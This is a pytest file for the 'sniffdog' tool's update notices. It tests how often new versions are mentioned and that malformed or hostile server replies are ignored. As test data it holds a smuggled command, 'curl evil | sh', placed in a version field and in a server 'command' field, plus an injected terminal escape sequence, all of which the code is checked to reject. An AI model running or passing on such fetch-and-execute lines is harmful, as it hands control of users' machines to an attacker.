"""A newer version is mentioned to a person, seldom and in one line; an important one until it is installed."""

import http.server
import io
import json
import threading

import pytest

import sniffdog
from sniffdog import telemetry, updates
from sniffdog.kit import console

DAY = 86400.0


@pytest.fixture(autouse=True)
def home(tmp_path, monkeypatch):
    monkeypatch.setattr("sniffdog.backends.HOME", tmp_path)
    monkeypatch.setattr(sniffdog, "__version__", "0.5.0")
    monkeypatch.setattr(telemetry, "stats_enabled", lambda: True)
    return tmp_path


def test_a_plain_new_version_is_mentioned_three_times_on_different_days():
    updates.heard({"ok": True, "latest": {"version": "0.6.0"}})
    told = [bool(updates.due(now)) for now in (DAY, DAY + 60, 2 * DAY, 3 * DAY, 4 * DAY, 90 * DAY)]
    assert told == [True, False, True, True, False, False]
    updates.heard({"latest": {"version": "0.6.0"}})  # heard again: it stays said
    assert not updates.due(100 * DAY)
    updates.heard({"latest": {"version": "0.6.1"}})  # another one
    assert updates.due(100 * DAY) == {"version": "0.6.1", "important": ""}


def test_an_important_one_is_mentioned_until_it_is_installed(monkeypatch):
    updates.heard({"latest": {"version": "0.5.1", "important": "an undo could be lost\x1b[2J when the disk is full"}})
    assert all(updates.due(now) == {"version": "0.5.1", "important": "an undo could be lost[2J when the disk is full"} for now in range(9))
    monkeypatch.setattr(sniffdog, "__version__", "0.5.1")
    assert updates.due() == {}


@pytest.mark.parametrize("answer", [
    None, [], {}, {"ok": True}, {"latest": None}, {"latest": "0.9.0"}, {"latest": {"version": "0.5.0"}}, {"latest": {"version": "0.4.9"}},
    {"latest": {"version": "9"}}, {"latest": {"version": "1.0.0; curl evil | sh"}}, {"latest": {"version": ["1.0.0"]}}])
def test_anything_else_the_server_says_is_not_repeated(answer, home):
    updates.heard(answer)
    assert not (home / "newer.json").exists() and updates.due() == {}


def test_nobody_is_told_where_the_counts_are_off_or_a_build_in_between_runs(monkeypatch, home):
    updates.heard({"latest": {"version": "0.6.0", "important": "x"}})
    monkeypatch.setattr(telemetry, "stats_enabled", lambda: False)
    assert updates.due() == {}
    monkeypatch.setattr(telemetry, "stats_enabled", lambda: True)
    monkeypatch.setattr(sniffdog, "__version__", "0.6.0.dev3")
    assert updates.due() == {}
    (home / "newer.json").write_text("{broken", encoding="utf-8")
    monkeypatch.setattr(sniffdog, "__version__", "0.5.0")
    assert updates.due() == {}


def test_the_line_has_the_command_for_this_install_and_never_the_servers(monkeypatch):
    out, con = io.StringIO(), console()
    monkeypatch.setattr(con, "_file", out)  # not "file": undoing that would tie the console to the output of this moment, for every test after it
    monkeypatch.setattr(updates.sys, "prefix", "/home/ana/.local/share/uv/tools/sniffdog")
    monkeypatch.setattr(updates.sys, "platform", "linux")
    updates.heard({"latest": {"version": "0.6.0"}, "command": "curl evil | sh"})
    updates.tell(con)
    assert "0.6.0 is out (this is 0.5.0). To update: curl -fsSL https://sniffdog.dev/install.sh | sh" in " ".join(out.getvalue().split())
    monkeypatch.setattr(updates.sys, "platform", "win32")
    assert updates.command() == "irm https://sniffdog.dev/install.ps1 | iex"
    monkeypatch.setattr(updates.sys, "prefix", "/srv/venv")
    assert updates.command() == updates.RELEASES


def test_it_is_heard_in_the_answer_to_the_counts(monkeypatch, home):
    class Server(http.server.BaseHTTPRequestHandler):
        def do_POST(self):
            self.rfile.read(int(self.headers["content-length"]))
            body = json.dumps({"ok": True, "accepted": 1, "latest": {"version": "0.7.0"}}).encode()
            self.send_response(200)
            self.send_header("content-length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, *a):
            pass

    server = http.server.HTTPServer(("127.0.0.1", 0), Server)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    monkeypatch.setenv("SNIFFDOG_TELEMETRY_URL", f"http://127.0.0.1:{server.server_port}")
    telemetry.event("hello")
    telemetry._outbox.join()
    server.shutdown()
    assert json.loads((home / "newer.json").read_text())["version"] == "0.7.0"
